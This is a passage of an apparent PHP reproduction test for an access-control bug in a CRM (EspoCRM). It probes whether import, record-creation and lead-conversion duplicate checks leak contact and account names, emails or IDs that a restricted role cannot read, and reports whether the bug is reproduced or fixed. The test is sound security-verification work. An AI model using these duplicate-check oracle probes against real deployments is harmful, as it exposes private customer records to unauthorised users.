            $setupApp,
            'repro_bug53_actor_b3',
            $password,
            [
                Account::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Account::ENTITY_TYPE => (object) [
                        'name' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_YES,
                        ],
                    ],
                ],
            ],
        );
        $createdUserIds[] = $actorB3->getId();

        $actorC1a = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug53_actor_c1a',
            $password,
            [
                Lead::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Account::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Contact::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Account::ENTITY_TYPE => (object) [
                        'name' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                    Contact::ENTITY_TYPE => (object) [
                        'name' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                ],
            ],
        );
        $createdUserIds[] = $actorC1a->getId();

        $actorC1b = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug53_actor_c1b',
            $password,
            [
                Lead::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Account::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Contact::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Account::ENTITY_TYPE => (object) [
                        'name' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                    Contact::ENTITY_TYPE => (object) [
                        'name' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                ],
            ],
        );
        $createdUserIds[] = $actorC1b->getId();

        $actorC2 = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug53_actor_c2',
            $password,
            [
                Lead::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Account::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Contact::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Account::ENTITY_TYPE => (object) [
                        'emailAddress' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                    Contact::ENTITY_TYPE => (object) [
                        'emailAddress' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                ],
            ],
        );
        $createdUserIds[] = $actorC2->getId();

        // 2. Seed disjoint target entities across Vectors A, B, and C.
        $victimContactA = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug53SecretFirstA',
            'lastName' => 'Bug53SecretLastA',
            'emailAddress' => 'bug53-secret-victim-a@example.test',
            'assignedUserId' => $victimUser->getId(),
        ]);
        $createdContactIds[] = $victimContactA->getId();

        $ownCtrlContactA = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug53OwnCtrlA',
            'lastName' => 'ReadableA',
            'emailAddress' => 'bug53-own-ctrl-a@example.test',
            'assignedUserId' => $actorA->getId(),
        ]);
        $createdContactIds[] = $ownCtrlContactA->getId();

        $targetContactB1a = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug53TargetB1aFirst',
            'lastName' => 'Bug53TargetB1aLast',
            'emailAddress' => 'bug53-secret-b1a@example.test',
        ]);
        $createdContactIds[] = $targetContactB1a->getId();

        $targetContactB1b = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug53TargetB1bFirst',
            'lastName' => 'Bug53TargetB1bLast',
            'emailAddress' => 'bug53-secret-b1b@example.test',
        ]);
        $createdContactIds[] = $targetContactB1b->getId();

        $targetContactB2 = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug53SecretFirstB2',
            'lastName' => 'Bug53SecretLastB2',
            'emailAddress' => 'bug53-target-b2@example.test',
        ]);
        $createdContactIds[] = $targetContactB2->getId();

        $secretAcctB3Name = 'BUG53 Secret Varchar Account B3';
        $targetAccountB3 = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => $secretAcctB3Name,
            'emailAddress' => 'bug53-target-b3@example.test',
        ]);
        $createdAccountIds[] = $targetAccountB3->getId();

        $secretAcctCName = 'BUG53 Secret M&A Account C';
        $secretAccountC = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => $secretAcctCName,
            'emailAddress' => 'bug53-secret-acct-c@example.test',
        ]);
        $createdAccountIds[] = $secretAccountC->getId();

        $secretContactC = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug53SecretFirstC',
            'lastName' => 'Bug53SecretLastC',
            'emailAddress' => 'bug53-secret-contact-c@example.test',
        ]);
        $createdContactIds[] = $secretContactC->getId();

        $secretAccountC2 = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => 'BUG53 Secret Oracle Account C2',
            'emailAddress' => 'bug53-secret-acct-c2@example.test',
        ]);
        $createdAccountIds[] = $secretAccountC2->getId();

        $secretContactC2 = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug53SecretFirstC2',
            'lastName' => 'Bug53SecretLastC2',
            'emailAddress' => 'bug53-secret-contact-c2@example.test',
        ]);
        $createdContactIds[] = $secretContactC2->getId();

        $makeLead = static function (string $lastName) use ($em, &$createdLeadIds): Lead {
            /** @var Lead $lead */
            $lead = $em->createEntity(Lead::ENTITY_TYPE, [
                'firstName' => 'Bug53Lead',
                'lastName' => $lastName,
                'status' => Lead::STATUS_NEW,
            ]);
            $createdLeadIds[] = $lead->getId();

            return $lead;
        };
        $leadCtrlC = $makeLead('ControlC');
        $leadC1aAccount = $makeLead('ProbeC1aAccount');
        $leadC1aContact = $makeLead('ProbeC1aContact');
        $leadC1b = $makeLead('ProbeC1b');
        $leadC2 = $makeLead('ProbeC2');

        // 3. Boot isolated authenticated Applications per actor.
        $authApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug53_auth', $password);
        $actorAApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug53_actor_a', $password);
        $actorB1App = reproBootAuthenticatedApp($applicationParams, 'repro_bug53_actor_b1', $password);
        $actorB2App = reproBootAuthenticatedApp($applicationParams, 'repro_bug53_actor_b2', $password);
        $actorB3App = reproBootAuthenticatedApp($applicationParams, 'repro_bug53_actor_b3', $password);
        $actorC1aApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug53_actor_c1a', $password);
        $actorC1bApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug53_actor_c1b', $password);
        $actorC2App = reproBootAuthenticatedApp($applicationParams, 'repro_bug53_actor_c2', $password);

        /** @var Acl $actorAAcl */
        $actorAAcl = $actorAApp->getContainer()->getByClass(Acl::class);
        /** @var Acl $c1aAcl */
        $c1aAcl = $actorC1aApp->getContainer()->getByClass(Acl::class);
        /** @var ServiceContainer $authSvcContainer */
        $authSvcContainer = $authApp->getContainer()->getByClass(ServiceContainer::class);
        /** @var ServiceContainer $b1SvcContainer */
        $b1SvcContainer = $actorB1App->getContainer()->getByClass(ServiceContainer::class);
        /** @var ServiceContainer $b2SvcContainer */
        $b2SvcContainer = $actorB2App->getContainer()->getByClass(ServiceContainer::class);
        /** @var ServiceContainer $b3SvcContainer */
        $b3SvcContainer = $actorB3App->getContainer()->getByClass(ServiceContainer::class);
        /** @var ServiceContainer $c1aSvcContainer */
        $c1aSvcContainer = $actorC1aApp->getContainer()->getByClass(ServiceContainer::class);
        /** @var ServiceContainer $c1bSvcContainer */
        $c1bSvcContainer = $actorC1bApp->getContainer()->getByClass(ServiceContainer::class);
        /** @var ServiceContainer $c2SvcContainer */
        $c2SvcContainer = $actorC2App->getContainer()->getByClass(ServiceContainer::class);

        $authContactSvc = $authSvcContainer->get(Contact::ENTITY_TYPE);
        $authAccountSvc = $authSvcContainer->get(Account::ENTITY_TYPE);
        $b1ContactSvc = $b1SvcContainer->get(Contact::ENTITY_TYPE);
        $b2ContactSvc = $b2SvcContainer->get(Contact::ENTITY_TYPE);
        $b3AccountSvc = $b3SvcContainer->get(Account::ENTITY_TYPE);

        $b1ReadTarget = $b1ContactSvc->read($targetContactB1a->getId(), ReadParams::create());
        $b2ReadTarget = $b2ContactSvc->read($targetContactB2->getId(), ReadParams::create());
        $b3ReadTarget = $b3AccountSvc->read($targetAccountB3->getId(), ReadParams::create());
        $c1aReadAcct = $c1aSvcContainer->get(Account::ENTITY_TYPE)->read($secretAccountC->getId(), ReadParams::create());
        $c1aReadContact = $c1aSvcContainer->get(Contact::ENTITY_TYPE)->read($secretContactC->getId(), ReadParams::create());
        $c1bReadAcct = $c1bSvcContainer->get(Account::ENTITY_TYPE)->read($secretAccountC->getId(), ReadParams::create());
        $c1bReadContact = $c1bSvcContainer->get(Contact::ENTITY_TYPE)->read($secretContactC->getId(), ReadParams::create());
        $c2ReadAcct = $c2SvcContainer->get(Account::ENTITY_TYPE)->read($secretAccountC2->getId(), ReadParams::create());
        $c2ReadContact = $c2SvcContainer->get(Contact::ENTITY_TYPE)->read($secretContactC2->getId(), ReadParams::create());

        $aclSanityOk = !$actorAAcl->checkEntityRead($victimContactA)
            && $actorAAcl->checkEntityRead($ownCtrlContactA)
            && !$c1aAcl->checkScope(Account::ENTITY_TYPE, Table::ACTION_CREATE)
            && !$c1aAcl->checkScope(Contact::ENTITY_TYPE, Table::ACTION_CREATE)
            && $b1ReadTarget->get('emailAddress') === null
            && $b2ReadTarget->get('name') === null
            && $b2ReadTarget->get('firstName') === null
            && $b2ReadTarget->get('lastName') === null
            && $b3ReadTarget->get('name') === null
            && $c1aReadAcct->get('name') === null
            && $c1aReadContact->get('name') === null
            && $c1bReadAcct->get('name') === null
            && $c1bReadContact->get('name') === null
            && $c2ReadAcct->get('emailAddress') === null
            && $c2ReadContact->get('emailAddress') === null;

        // 4. Vector A: Import Finder::checkByWhere() cross-tenant duplicate oracle.
        /** @var EntityManager $actorAEm */
        $actorAEm = $actorAApp->getContainer()->getByClass(EntityManager::class);
        /** @var User $actorAUser */
        $actorAUser = $actorAApp->getContainer()->getByClass(User::class);

        $runImportProbe = static function (string $csvName, string $csvBody) use (
            $actorAApp,
            $actorAEm,
            $actorAUser,
            &$createdImportIds,
            &$createdAttachmentIds,
        ): ImportResult {
            $att = reproCreateCsvAttachment($actorAEm, $csvName, $csvBody);
            $createdAttachmentIds[] = $att->getId();
            $tool = $actorAApp->getInjectableFactory()->create(ImportTool::class);
            $tool
                ->setUser($actorAUser)
                ->setEntityType(Contact::ENTITY_TYPE)
                ->setParams(
                    ImportParams::create()
                        ->withHeaderRow(true)
                        ->withDefaultValues(['assignedUserId' => $actorAUser->getId()])
                )
                ->setAttachmentId($att->getId())
                ->setAttributeList(['firstName', 'lastName', 'emailAddress']);
            $res = $tool->run();
            $impId = $res->getId();
            if (is_string($impId) && $impId !== '') {
                $createdImportIds[] = $impId;
            }

            return $res;
        };

        $resPA = $runImportProbe(
            'bug53-pa.csv',
            "firstName,lastName,emailAddress\nBug53OwnDupProbeA,UniqueOwnA,bug53-own-ctrl-a@example.test\n",
        );
        $paControlOk = $resPA->getCountCreated() === 1
            && $resPA->getCountError() === 0
            && $resPA->getCountDuplicate() === 1;

        $resVA1 = $runImportProbe(
            'bug53-va1.csv',
            "firstName,lastName,emailAddress\nBug53ProbeA1,UniqueA1,bug53-secret-victim-a@example.test\n",
        );
        $va1ImportClean = $resVA1->getCountCreated() === 1 && $resVA1->getCountError() === 0;
        $va1Bypassed = $resVA1->getCountDuplicate() > 0;

        $resVA2 = $runImportProbe(
            'bug53-va2.csv',
            "firstName,lastName,emailAddress\nBug53SecretFirstA,Bug53SecretLastA,bug53-unique-probe-a2@example.test\n",
        );
        $va2ImportClean = $resVA2->getCountCreated() === 1 && $resVA2->getCountError() === 0;
        $va2Bypassed = $resVA2->getCountDuplicate() > 0;

        // 5. Vector B: POST /Contact read=no field oracle via DuplicateWhereBuilders\General.
        $pb1ControlOk = false;
        try {
            $createdPb1 = $b1ContactSvc->create(
                (object) [
                    'firstName' => 'Bug53TargetB1aFirst',
                    'lastName' => 'Bug53TargetB1aLast',
                ],
                CreateParams::create(),
            );
            $createdContactIds[] = $createdPb1->getId();
        } catch (Conflict $e) {
            $pb1ControlOk = str_contains((string) ($e->getBody() ?? ''), $targetContactB1a->getId());
        }

        $pb2ControlOk = false;
        try {
            $createdPb2 = $authContactSvc->create(
                (object) [
                    'firstName' => 'Bug53AuthProbeB',
                    'lastName' => 'UniqueAuthB',
                    'emailAddress' => 'bug53-secret-b1a@example.test',
                ],
                CreateParams::create(),
            );
            $createdContactIds[] = $createdPb2->getId();
        } catch (Conflict $e) {
            $pb2ControlOk = str_contains((string) ($e->getBody() ?? ''), $targetContactB1a->getId());
        }

        $pb3ControlOk = false;
        try {
            $createdPb3 = $authAccountSvc->create(
                (object) [
                    'name' => $secretAcctB3Name,
                ],
                CreateParams::create(),
            );
            $createdAccountIds[] = $createdPb3->getId();
        } catch (Conflict $e) {
            $pb3ControlOk = str_contains((string) ($e->getBody() ?? ''), $targetAccountB3->getId());
        }

        $runCreateOracleProbe = static function (
            \Espo\Core\Record\Service $svc,
            stdClass $payload,
            string $targetId,
            callable $trackCreatedId,
        ): array {
            $threwConflict = false;
            $threwForbidden = false;
            $createdDistinct = false;
            $bodyLeakedTarget = false;
            try {
                $created = $svc->create($payload, CreateParams::create());
                $createdId = $created->getId();
                $trackCreatedId($createdId);
                $createdDistinct = $createdId !== '' && $createdId !== $targetId;
            } catch (Conflict $e) {
                $threwConflict = true;
                $bodyLeakedTarget = str_contains((string) ($e->getBody() ?? ''), $targetId);
            } catch (Forbidden $e) {
                $threwForbidden = true;
                $bodyLeakedTarget = str_contains($e->getMessage(), $targetId);
            }

            return [
                'threwConflict' => $threwConflict,
                'threwForbidden' => $threwForbidden,
                'createdDistinct' => $createdDistinct,
                'bodyLeakedTarget' => $bodyLeakedTarget,
                'bypassed' => $threwConflict || $bodyLeakedTarget,
                'validOutcome' => $threwConflict || $createdDistinct,
            ];
        };

        $trackContactId = static function (string $id) use (&$createdContactIds): void {
            if ($id !== '') {
                $createdContactIds[] = $id;
            }
        };
        $trackAccountId = static function (string $id) use (&$createdAccountIds): void {
            if ($id !== '') {
                $createdAccountIds[] = $id;
            }
        };

        $vb1a = $runCreateOracleProbe(
            $b1ContactSvc,
            (object) [
                'firstName' => 'Bug53ProbeB1a',
                'lastName' => 'UniqueB1a',
                'emailAddress' => 'bug53-secret-b1a@example.test',
            ],
            $targetContactB1a->getId(),
            $trackContactId,
        );
        $vb1b = $runCreateOracleProbe(
            $b1ContactSvc,
            (object) [
                'firstName' => 'Bug53ProbeB1b',
                'lastName' => 'UniqueB1b',
                'emailAddressData' => [
                    (object) [
                        'emailAddress' => 'bug53-secret-b1b@example.test',
                        'primary' => true,
                    ],
                ],
            ],
            $targetContactB1b->getId(),
            $trackContactId,
        );
        $vb2 = $runCreateOracleProbe(
            $b2ContactSvc,
            (object) [
                'firstName' => 'Bug53SecretFirstB2',
                'lastName' => 'Bug53SecretLastB2',
            ],
            $targetContactB2->getId(),
            $trackContactId,
        );
        $vb3 = $runCreateOracleProbe(
            $b3AccountSvc,
            (object) [
                'name' => $secretAcctB3Name,
            ],
            $targetAccountB3->getId(),
            $trackAccountId,
        );

        // 6. Vector C: Lead\ConvertService::processDuplicateCheck() create=no bypass, plaintext name exfil & read=no oracle.
        $authConvertSvc = $authApp->getInjectableFactory()->create(LeadConvertService::class);
        $c1aConvertSvc = $actorC1aApp->getInjectableFactory()->create(LeadConvertService::class);
        $c1bConvertSvc = $actorC1bApp->getInjectableFactory()->create(LeadConvertService::class);
        $c2ConvertSvc = $actorC2App->getInjectableFactory()->create(LeadConvertService::class);

        $pcControlOk = false;
        try {
            $authConvertSvc->convert(
                $leadCtrlC->getId(),
                LeadConvertValues::create()
                    ->with(Account::ENTITY_TYPE, (object) [
                        'name' => 'Bug53NonMatchCtrlAcct',
                        'emailAddress' => 'bug53-secret-acct-c@example.test',
                    ])
                    ->with(Contact::ENTITY_TYPE, (object) [
                        'firstName' => 'Bug53NonMatchCtrl',
                        'lastName' => 'ContactC',
                        'emailAddress' => 'bug53-secret-contact-c@example.test',
                    ]),
                new LeadConvertParams(false),
            );
        } catch (Conflict $e) {
            $pcBody = (string) ($e->getBody() ?? '');
            $pcControlOk = str_contains($pcBody, $secretAccountC->getId())
                && str_contains($pcBody, $secretAcctCName)
                && str_contains($pcBody, $secretContactC->getId())
                && str_contains($pcBody, 'Bug53SecretFirstC Bug53SecretLastC');
        }

        // VC1a: disjoint Account-only & Contact-only create=no probes (catches partial fixes).
        /**
         * @param list<string> $secretNeedles
         * @return array{conflict: bool, forbidden: bool, leakedName: bool, leadUnconverted: bool, bypassed: bool}
         */
        $runCreateNoProbe = static function (
            Lead $lead,
            LeadConvertValues $values,
            array $secretNeedles,
        ) use ($c1aConvertSvc, $em, &$createdAccountIds, &$createdContactIds): array {
            $threwConflict = false;
            $threwForbidden = false;
            $leakedName = false;
            try {
                $c1aConvertSvc->convert($lead->getId(), $values, new LeadConvertParams(false));
            } catch (Conflict $e) {
                $threwConflict = true;
                $body = (string) ($e->getBody() ?? '');
                foreach ($secretNeedles as $needle) {
                    if (str_contains($body, $needle)) {
                        $leakedName = true;
                    }
                }
            } catch (Forbidden $e) {
                $threwForbidden = true;
                $errText = $e->getMessage() . ' ' . (string) ($e->getBody() ?? '');
                foreach ($secretNeedles as $needle) {
                    if (str_contains($errText, $needle)) {
                        $leakedName = true;
                    }
                }
            }
            $leadAfter = $em->getRDBRepositoryByClass(Lead::class)->getById($lead->getId());
            if ($leadAfter !== null) {
                $aId = $leadAfter->get('createdAccountId');
                if (is_string($aId) && $aId !== '') {
                    $createdAccountIds[] = $aId;
                }
                $cId = $leadAfter->get('createdContactId');
                if (is_string($cId) && $cId !== '') {
                    $createdContactIds[] = $cId;
                }
            }
            $leadUnconverted = $leadAfter !== null && $leadAfter->get('status') !== Lead::STATUS_CONVERTED;

            return [
                'conflict' => $threwConflict,
                'forbidden' => $threwForbidden,
                'leakedName' => $leakedName,
                'leadUnconverted' => $leadUnconverted,
                'bypassed' => $threwConflict || $leakedName || !$threwForbidden || !$leadUnconverted,
            ];
        };

        $vc1aAccount = $runCreateNoProbe(
            $leadC1aAccount,
            LeadConvertValues::create()->with(Account::ENTITY_TYPE, (object) [
                'emailAddress' => 'bug53-secret-acct-c@example.test',
            ]),
            [$secretAcctCName],
        );
        $vc1aContact = $runCreateNoProbe(
            $leadC1aContact,
            LeadConvertValues::create()->with(Contact::ENTITY_TYPE, (object) [
                'emailAddress' => 'bug53-secret-contact-c@example.test',
            ]),
            ['Bug53SecretFirstC', 'Bug53SecretLastC'],
        );

        // VC1b: create=yes + name read=no, edit=no -> MUST still return Conflict with BOTH duplicate IDs,
        // and MUST NOT leak plaintext Account.name / Contact.name.
        $vc1bThrewConflict = false;
        $vc1bThrewForbidden = false;
        $vc1bHasBothDupEntries = false;
        $vc1bLeakedAccountName = false;
        $vc1bLeakedContactName = false;
        try {
            $c1bConvertSvc->convert(
                $leadC1b->getId(),
                LeadConvertValues::create()
                    ->with(Account::ENTITY_TYPE, (object) [
                        'emailAddress' => 'bug53-secret-acct-c@example.test',
                    ])
                    ->with(Contact::ENTITY_TYPE, (object) [
                        'emailAddress' => 'bug53-secret-contact-c@example.test',
                    ]),
                new LeadConvertParams(false),
            );
        } catch (Conflict $e) {
            $vc1bThrewConflict = true;
            $c1bBody = (string) ($e->getBody() ?? '');
            $decodedC1b = json_decode($c1bBody, true);
            $foundAcctDup = false;
            $foundContactDup = false;
            if (is_array($decodedC1b)) {
                foreach ($decodedC1b as $item) {
                    if (!is_array($item)) {
                        continue;
                    }
                    $itemId = $item['id'] ?? null;
                    $itemType = $item['_entityType'] ?? null;
                    $itemName = $item['name'] ?? null;
                    if ($itemId === $secretAccountC->getId() && $itemType === Account::ENTITY_TYPE) {
                        $foundAcctDup = true;
                        if (is_string($itemName) && $itemName !== '' && $itemName !== $secretAccountC->getId()) {
                            $vc1bLeakedAccountName = true;
                        }
                    }
                    if ($itemId === $secretContactC->getId() && $itemType === Contact::ENTITY_TYPE) {
                        $foundContactDup = true;
                        if (is_string($itemName) && $itemName !== '' && $itemName !== $secretContactC->getId()) {
                            $vc1bLeakedContactName = true;
                        }
                    }
                }
            }
            $vc1bHasBothDupEntries = $foundAcctDup && $foundContactDup;
            $vc1bLeakedAccountName = $vc1bLeakedAccountName || str_contains($c1bBody, $secretAcctCName);
            $vc1bLeakedContactName = $vc1bLeakedContactName
                || str_contains($c1bBody, 'Bug53SecretFirstC')
                || str_contains($c1bBody, 'Bug53SecretLastC');
        } catch (Forbidden) {
            $vc1bThrewForbidden = true;
        }
        $vc1bValidOutcome = $vc1bThrewConflict && $vc1bHasBothDupEntries;
        $vc1bBypassed = $vc1bThrewConflict && ($vc1bLeakedAccountName || $vc1bLeakedContactName);

        // VC2: create=yes + Role-UI-default emailAddress read=no, edit=no -> must NOT act as duplicate oracle
        // (permitted Lead conversion must either hit Conflict on unfixed build or succeed converting on fixed build).
        $vc2ThrewConflict = false;
        $vc2ThrewForbidden = false;
        $vc2Converted = false;
        $vc2LeakedTarget = false;
        try {
            $c2ConvertSvc->convert(
                $leadC2->getId(),
                LeadConvertValues::create()
                    ->with(Account::ENTITY_TYPE, (object) [
                        'name' => 'Bug53UniqueConvertedAcctC2',
                        'emailAddress' => 'bug53-secret-acct-c2@example.test',
                    ])
                    ->with(Contact::ENTITY_TYPE, (object) [
                        'firstName' => 'Bug53UniqueC2',
                        'lastName' => 'ConvertedContactC2',
                        'emailAddress' => 'bug53-secret-contact-c2@example.test',
                    ]),
                new LeadConvertParams(false),
            );
            $leadC2After = $em->getRDBRepositoryByClass(Lead::class)->getById($leadC2->getId());
            $vc2Converted = $leadC2After !== null && $leadC2After->get('status') === Lead::STATUS_CONVERTED;
            if ($leadC2After !== null) {
                $convAcctId = $leadC2After->get('createdAccountId');
                if (is_string($convAcctId) && $convAcctId !== '') {
                    $createdAccountIds[] = $convAcctId;
                }
                $convContactId = $leadC2After->get('createdContactId');
                if (is_string($convContactId) && $convContactId !== '') {
                    $createdContactIds[] = $convContactId;
                }
            }
        } catch (Conflict $e) {
            $vc2ThrewConflict = true;
            $c2Body = (string) ($e->getBody() ?? '');
            $vc2LeakedTarget = str_contains($c2Body, $secretAccountC2->getId())
                || str_contains($c2Body, $secretContactC2->getId());
        } catch (Forbidden $e) {
            $vc2ThrewForbidden = true;
            $vc2LeakedTarget = str_contains($e->getMessage(), $secretAccountC2->getId())
                || str_contains($e->getMessage(), $secretContactC2->getId());
        }
        $vc2ValidOutcome = $vc2ThrewConflict || $vc2Converted;
        $vc2Bypassed = $vc2ThrewConflict || $vc2LeakedTarget;
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $createdImportIds): void {
                foreach ($createdImportIds as $impId) {
                    $imp = $em->getRDBRepositoryByClass(ImportEntity::class)->getById($impId);
                    if ($imp !== null) {
                        $em->removeEntity($imp);
                    }
                }
            },
            static function () use ($em, $createdAttachmentIds): void {
                foreach ($createdAttachmentIds as $attId) {
                    $att = $em->getRDBRepositoryByClass(Attachment::class)->getById($attId);
                    if ($att !== null) {
                        $em->removeEntity($att);
                    }
                }
            },
            static function () use ($em, $createdLeadIds): void {
                foreach ($createdLeadIds as $lid) {
                    $lead = $em->getRDBRepositoryByClass(Lead::class)->getById($lid);
                    if ($lead !== null) {
                        $em->removeEntity($lead);
                    }
                }
            },
            static function () use ($em, $createdContactIds): void {
                foreach ($createdContactIds as $cid) {
                    $contact = $em->getRDBRepositoryByClass(Contact::class)->getById($cid);
                    if ($contact !== null) {
                        $em->removeEntity($contact);
                    }
                }
            },
            static function () use ($em, $createdAccountIds): void {
                foreach ($createdAccountIds as $aid) {
                    $acct = $em->getRDBRepositoryByClass(Account::class)->getById($aid);
                    if ($acct !== null) {
                        $em->removeEntity($acct);
                    }
                }
            },
            static function () use ($em, $createdUserIds): void {
                foreach ($createdUserIds as $uid) {
                    $u = $em->getRDBRepositoryByClass(User::class)->getById($uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
        );
    }

    $controlsOk = $aclSanityOk
        && $paControlOk
        && $pb1ControlOk
        && $pb2ControlOk
        && $pb3ControlOk
        && $pcControlOk
        && $va1ImportClean
        && $va2ImportClean
        && $vb1a['validOutcome']
        && $vb1b['validOutcome']
        && $vb2['validOutcome']
        && $vb3['validOutcome']
        && $vc1bValidOutcome
        && $vc2ValidOutcome;

    $anyBypassed = $va1Bypassed
        || $va2Bypassed
        || $vb1a['bypassed']
        || $vb1b['bypassed']
        || $vb2['bypassed']
        || $vb3['bypassed']
        || $vc1aAccount['bypassed']
        || $vc1aContact['bypassed']
        || $vc1bBypassed
        || $vc2Bypassed;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($anyBypassed) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_53_ID,
        'status' => $status,
        'expected' => 'Authorized duplicate checks succeed (PA/PB1/PB2/PB3/PC); Import Finder::checkByWhere() enforces '
            . 'record-level read ACL so unreadable Contacts do not flag duplicates (VA1/VA2); POST /Contact & POST /Account '
            . 'DuplicateWhereBuilders\General ignores read=no fields (emailAddress/emailAddressData/name/Account.name, '
            . 'VB1a/VB1b/VB2/VB3); Lead\ConvertService::processDuplicateCheck() enforces ACTION_CREATE separately for '
            . 'Account & Contact (VC1a_acct/VC1a_contact), preserves duplicate IDs while stripping read=no Account.name/'
            . 'Contact.name via output ACL (VC1b), and ignores read=no,edit=no emailAddress oracle inputs (VC2).',
        'actual' => sprintf(
            'ctrls(acl=%s,PA=%s,PB1=%s,PB2=%s,PB3=%s,PC=%s); VA1_importEmail=%s(dup=%d); VA2_importName=%s(dup=%d); '
            . 'VB1a_email=%s; VB1b_emailData=%s; VB2_name=%s; VB3_acctName=%s; '
            . 'VC1a_acct=%s(c=%s,f=%s,leak=%s); VC1a_contact=%s(c=%s,f=%s,leak=%s); '
            . 'VC1b_nameExfil=%s(bothIds=%s,acct=%s,contact=%s); VC2_readNoEmail=%s(c=%s,conv=%s).',
            $aclSanityOk ? 'YES' : 'NO',
            $paControlOk ? 'YES' : 'NO',
            $pb1ControlOk ? 'YES' : 'NO',
            $pb2ControlOk ? 'YES' : 'NO',
            $pb3ControlOk ? 'YES' : 'NO',
            $pcControlOk ? 'YES' : 'NO',
            $va1Bypassed ? 'REPRO' : 'BLOCKED',
            $resVA1->getCountDuplicate(),
            $va2Bypassed ? 'REPRO' : 'BLOCKED',
            $resVA2->getCountDuplicate(),
            $vb1a['bypassed'] ? 'REPRO' : 'BLOCKED',
            $vb1b['bypassed'] ? 'REPRO' : 'BLOCKED',
            $vb2['bypassed'] ? 'REPRO' : 'BLOCKED',
            $vb3['bypassed'] ? 'REPRO' : 'BLOCKED',
            $vc1aAccount['bypassed'] ? 'REPRO' : 'BLOCKED',
            $vc1aAccount['conflict'] ? 'Y' : 'N',
            $vc1aAccount['forbidden'] ? 'Y' : 'N',
            $vc1aAccount['leakedName'] ? 'Y' : 'N',
            $vc1aContact['bypassed'] ? 'REPRO' : 'BLOCKED',
            $vc1aContact['conflict'] ? 'Y' : 'N',
